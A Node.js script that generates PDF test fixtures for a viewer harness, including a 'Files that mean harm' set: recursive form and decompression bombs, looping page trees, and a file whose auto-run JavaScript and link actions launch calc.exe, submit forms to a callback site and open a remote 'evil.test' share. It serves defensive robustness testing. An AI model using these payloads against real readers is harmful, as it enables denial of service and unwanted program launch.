// Makes the PDFs that pdf-shell.ps1 opens. All are written here, so every word, place and trick in them is known.
// node pdf-files.js <folder>
const fs = require('fs'), path = require('path'), zlib = require('zlib'), crypto = require('crypto');

const FONT = '<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>';
const stream = (data, more = '') => Buffer.concat([Buffer.from(`<< /Length ${data.length} ${more} >>\nstream\n`), Buffer.from(data), Buffer.from('\nendstream')]);
const packed = (data, more = '') => stream(zlib.deflateSync(data, { level: 9 }), `/Filter /FlateDecode ${more}`);

// objects: strings or buffers, number 1 is the catalog.
function pdf(objects, trailer = '') {
  const parts = [Buffer.from('%PDF-1.7\n%\xE2\xE3\xCF\xD3\n', 'latin1')], at = [];
  let size = parts[0].length;
  const add = (b) => { parts.push(b); size += b.length; };
  objects.forEach((o, i) => { at.push(size); add(Buffer.concat([Buffer.from(`${i + 1} 0 obj\n`), Buffer.from(o), Buffer.from('\nendobj\n')])); });
  const table = size;
  add(Buffer.from(`xref\n0 ${objects.length + 1}\n0000000000 65535 f \n` + at.map((n) => `${String(n).padStart(10, '0')} 00000 n \n`).join('')));
  add(Buffer.from(`trailer\n<< /Size ${objects.length + 1} /Root 1 0 R ${trailer} >>\nstartxref\n${table}\n%%EOF\n`));
  return Buffer.concat(parts);
}

const escape = (s) => s.replace(/[\\()]/g, '\\$&');
const line = (x, y, size, text) => `BT /F ${size} Tf ${x} ${y} Td (${escape(text)}) Tj ET\n`;

// Pages of [content, extra entries]; `more` are objects after them, from number 3 + 2 * pages on.
function pages(list, more = [], catalog = '') {
  const kids = list.map((_, i) => `${4 + 2 * i} 0 R`).join(' ');
  const objects = [`<< /Type /Catalog /Pages 2 0 R ${catalog} >>`, `<< /Type /Pages /Kids [${kids}] /Count ${list.length} /MediaBox [0 0 612 792] /Resources << /Font << /F 3 0 R >> >> >>`, FONT];
  for (const [content, extra = ''] of list) objects.push(`<< /Type /Page /Parent 2 0 R /Contents ${objects.length + 2} 0 R ${extra} >>`, packed(Buffer.from(content)));
  return pdf([...objects, ...more]);
}

// Colour blocks in the corners tell later whether a page is drawn, turned and in its place.
const corners = '1 0 0 rg 0 752 40 40 re f 0 0.6 0 rg 572 752 40 40 re f 0 0 1 rg 0 0 40 40 re f 0 g\n';

function simple(site) {
  const first = corners + line(72, 700, 24, 'Crisp test file') + line(72, 660, 12, 'The quick brown fox jumps over the lazy dog.') + line(72, 640, 12, 'A second line with the word zebra in it.') + line(72, 600, 12, 'Go to page 3') + line(72, 580, 12, 'Visit the site') + line(72, 560, 12, 'Plain HTTP');
  const note = (y, rest) => `<< /Type /Annot /Subtype /Link /Border [0 0 0] /Rect [70 ${y - 4} 160 ${y + 12}] ${rest} >>`;
  const links = `/Annots [${note(600, '/Dest [8 0 R /XYZ 0 500 0]')} ${note(580, `/A << /S /URI /URI (${site}/landed.html) >>`)} ${note(540, `/A << /S /URI /URI (javascript:top.location="${site}/script") >>`)} ${note(520, '/A << /S /Launch /F (calc.exe) >>')}]`;
  return [[first, links], [corners + line(72, 700, 24, 'Page two') + line(72, 660, 12, 'The word walrus is only here.')], [corners + line(72, 700, 24, 'Page three') + line(72, 500, 12, 'The link leads here.')]];
}

// Ten words to a line, forty lines to a page; every word is used once in the whole file.
function many(count) {
  const list = [];
  for (let p = 0; p < count; p++) {
    let text = corners;
    for (let l = 0; l < 40; l++) text += line(50, 740 - l * 17, 9, Array.from({ length: 10 }, (_, w) => `w${(p * 400 + l * 10 + w).toString(36)}x`).join(' '));
    list.push([text]);
  }
  return pages(list);
}

// Encryption as old PDFs have it: RC4 with 128 bits (version 2, revision 3).
function protectedFile(word) {
  const rc4 = (key, data) => {
    const s = Uint8Array.from({ length: 256 }, (_, i) => i), out = Buffer.from(data);
    for (let i = 0, j = 0; i < 256; i++) { j = (j + s[i] + key[i % key.length]) & 255; [s[i], s[j]] = [s[j], s[i]]; }
    for (let n = 0, i = 0, j = 0; n < out.length; n++) { i = (i + 1) & 255; j = (j + s[i]) & 255; [s[i], s[j]] = [s[j], s[i]]; out[n] ^= s[(s[i] + s[j]) & 255]; }
    return out;
  };
  const md5 = (...b) => crypto.createHash('md5').update(Buffer.concat(b)).digest();
  const fill = Buffer.from('28BF4E5E4E758A4164004E56FFFA01082E2E00B6D0683E802F0CA9FE6453697A', 'hex');
  const pad = (s) => Buffer.concat([Buffer.from(s), fill]).subarray(0, 32);
  const rounds = (key, data) => { for (let i = 0; i < 20; i++) data = rc4(key.map((b) => b ^ i), data); return data; };
  const id = md5(Buffer.from('crisp')), may = Buffer.from([0xfc, 0xff, 0xff, 0xff]);
  let ownerKey = md5(pad('owner'));
  for (let i = 0; i < 50; i++) ownerKey = md5(ownerKey);
  const O = rounds(ownerKey, pad(word));
  let key = md5(pad(word), O, may, id);
  for (let i = 0; i < 50; i++) key = md5(key);
  const U = Buffer.concat([rounds(key, md5(fill, id)), Buffer.alloc(16)]);
  const own = (n, data) => rc4(md5(key, Buffer.from([n & 255, n >> 8, 0, 0, 0])), data);
  const content = own(5, zlib.deflateSync(Buffer.from(corners + line(72, 700, 24, 'The secret is out'))));
  const hex = (b) => `<${b.toString('hex')}>`;
  return pdf(['<< /Type /Catalog /Pages 2 0 R >>', '<< /Type /Pages /Kids [4 0 R] /Count 1 /MediaBox [0 0 612 792] /Resources << /Font << /F 3 0 R >> >> >>', FONT, '<< /Type /Page /Parent 2 0 R /Contents 5 0 R >>', stream(content, '/Filter /FlateDecode'),
    `<< /Filter /Standard /V 2 /R 3 /Length 128 /P -4 /O ${hex(O)} /U ${hex(U)} >>`], `/Encrypt 6 0 R /ID [${hex(id)} ${hex(id)}]`);
}

// ---- Files that mean harm ----

const good = corners + line(72, 700, 24, 'Still here');
// Every page is good apart from number 2, which does `content` with the objects in `more`.
const around = (content, more, resources) => pages([[good], [content, `/Resources << /Font << /F 3 0 R >> ${resources} >>`], [good]], more);
const form = (content, resources) => packed(Buffer.from(content), `/Type /XObject /Subtype /Form /BBox [0 0 612 792] /Resources << ${resources} >>`);

const harm = (site) => ({
  // Each form draws the next one ten times: 10^15 squares.
  'laughs': () => around('/X Do', Array.from({ length: 16 }, (_, i) => form(i === 15 ? '0 0 9 9 re f' : '/X Do '.repeat(10), i === 15 ? '' : `/XObject << /X ${11 + i} 0 R >>`)), '/XObject << /X 10 0 R >>'),
  'itself': () => around('/X Do', [form('/X Do /X Do', '/XObject << /X 10 0 R >>')], '/XObject << /X 10 0 R >>'),
  // 900 MB of zeros in under 1 MB.
  'bomb-page': () => pages([[good], [Buffer.concat([Buffer.from('0 g '), Buffer.alloc(900e6, 32)])], [good]]),
  'bomb-image': () => around('q 612 0 0 792 0 0 cm /I Do Q', [stream(zlib.deflateSync(Buffer.alloc(60000 * 12000), { level: 9 }), '/Filter /FlateDecode /Type /XObject /Subtype /Image /Width 60000 /Height 60000 /BitsPerComponent 8 /ColorSpace /DeviceGray')], '/XObject << /I 10 0 R >>'),
  // A pattern of tiny tiles over the whole page.
  'tiles': () => around('/Pattern cs /P scn 0 0 612 792 re f', [packed(Buffer.from('0 0 .01 .01 re f'), '/Type /Pattern /PatternType 1 /PaintType 1 /TilingType 1 /BBox [0 0 .02 .02] /XStep .02 /YStep .02 /Resources << >>')], '/Pattern << /P 10 0 R >>'),
  'program': () => around('/S sh', ['<< /ShadingType 1 /ColorSpace /DeviceGray /Domain [0 612 0 792] /Function 11 0 R >>', stream(`{ ${'dup mul sqrt sin cos abs '.repeat(20000)} pop }`, '/FunctionType 4 /Domain [0 612 0 792] /Range [0 1]')], '/Shading << /S 10 0 R >>'),
  'huge-page': () => pages([[good], [good, '/MediaBox [0 0 1e9 1e9]'], [good, '/MediaBox [0 0 99999 1]']]),
  'pages-loop': () => pdf(['<< /Type /Catalog /Pages 2 0 R >>', '<< /Type /Pages /Kids [3 0 R 2 0 R 3 0 R] /Count 2147483647 >>', '<< /Type /Pages /Parent 2 0 R /Kids [2 0 R 3 0 R] /Count -5 >>']),
  'asks': () => pdf([`<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /JavaScript /JS (app.launchURL\\("${site}/ran"\\); this.submitForm\\("${site}/ran"\\)) /Next << /S /URI /URI (${site}/ran) >> >> /AA << /WC << /S /URI /URI (${site}/ran) >> >> /Names << /JavaScript << /Names [(a) << /S /JavaScript /JS (app.alert\\(1\\)) >>] >> >> >>`,
    '<< /Type /Pages /Kids [4 0 R] /Count 1 /MediaBox [0 0 612 792] /Resources << /Font << /F 3 0 R >> >> >>', FONT,
    `<< /Type /Page /Parent 2 0 R /Contents 5 0 R /AA << /O << /S /Launch /Win << /F (calc.exe) >> >> >> /Annots [<< /Subtype /Link /Rect [0 0 612 792] /A << /S /Launch /F (calc.exe) /Next << /S /SubmitForm /F (${site}/ran) >> >> >> << /Subtype /Link /Rect [0 0 612 792] /A << /S /GoToR /F (//evil.test/share/x.pdf) >> >>] >>`, packed(Buffer.from(good + '/X Do')),
    `<< /Type /XObject /Subtype /Image /Width 9 /Height 9 /F (${site}/ran) /Length 0 >>`]),
  'cut': () => pages(simple(site)).subarray(0, 900),
  'nonsense': () => Buffer.concat([Buffer.from('%PDF-1.7\n'), crypto.createHash('sha512').update('x').digest(), Buffer.alloc(50000, '<<[(')]),
});

module.exports = { simple, many, protectedFile, harm, pages };

if (require.main === module) {
  const [folder, site = 'http://127.0.0.1'] = process.argv.slice(2);
  fs.mkdirSync(folder, { recursive: true });
  const save = (name, data) => fs.writeFileSync(path.join(folder, name + '.pdf'), data);
  save('simple', pages(simple(site)));
  save('many', many(100));
  save('most', many(500));
  save('password', protectedFile('open sesame'));
  for (const [name, make] of Object.entries(harm(site))) save(`harm-${name}`, make());
  for (const f of fs.readdirSync(folder)) console.log(f, fs.statSync(path.join(folder, f)).size);
}
